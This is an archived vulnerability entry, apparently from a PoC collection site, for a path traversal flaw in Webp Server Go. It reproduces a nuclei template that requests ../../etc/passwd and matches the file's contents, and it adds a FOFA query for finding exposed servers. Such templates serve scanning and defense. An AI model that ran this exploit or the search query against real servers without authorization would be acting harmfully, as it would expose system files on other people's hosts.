---
title: 'webp-server-lfi: Webp Server Go - Path Traversal'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Webp Server Go
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webp-server-lfi.yaml
biupoc_url: https://poc.biu.life/ti/MLyrkmrADTI2TXhaN291BSB061jYhu_iEqfsu98jir48C4DJlr2k6qlJHmM9HQT8KZqkl8GN39EH5cSG-kYT9CUx
references:
- https://github.com/webp-sh/webp_server_go/issues/92
- https://opencve.ameos.net/cve/?vendor=webp&product=webp_server_go
- https://cxsecurity.com/cvepokaz/CVE-2021-46104/
- https://imp.ress.me/blog/2024-04-21/geekctf-2024/
- https://scanrepeat.com/vulnerability-database/
---

# webp-server-lfi: Webp Server Go - Path Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MLyrkmrADTI2TXhaN291BSB061jYhu_iEqfsu98jir48C4DJlr2k6qlJHmM9HQT8KZqkl8GN39EH5cSG-kYT9CUx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Webp Server Go
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Webp Server Go has an Path Traversal vulnerability. Attackers can use the vulnerability to access arbitraty file.

## PoC

```yaml
id: webp-server-lfi

info:
  name: Webp Server Go - Path Traversal
  author: ritikchaddha
  severity: high
  description: |
    Webp Server Go has an Path Traversal vulnerability. Attackers can use the vulnerability to access arbitraty file.
  reference:
    - https://github.com/webp-sh/webp_server_go/issues/92
  metadata:
    max-request: 1
    verified: true
    fofa-query: header="Webp-Server-Go"
  tags: webp,webp-server,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/../../../../../../../../../../../etc/passwd"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "regex('root:.*:0:0:', body)"
          - 'contains(server, "Webp-Server-Go")'
          - "status_code == 200"
        condition: and
# digest: 4a0a00473045022100afccf9d5bc55474bd42ef2f08d0581d6b85598b6d745d1365af527b03c2d1f26022043004a7c4fbaff471915a8647db0cf0222f2f9706f2c1943d0e8b22ae33241ed:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_webp-server-lfi-webp-server-go-path-traversal.yaml`](../../pocs/2025/2025_webp-server-lfi-webp-server-go-path-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webp-server-lfi.yaml
- https://github.com/webp-sh/webp_server_go/issues/92
- https://opencve.ameos.net/cve/?vendor=webp&product=webp_server_go
- https://cxsecurity.com/cvepokaz/CVE-2021-46104/
- https://imp.ress.me/blog/2024-04-21/geekctf-2024/
- https://scanrepeat.com/vulnerability-database/
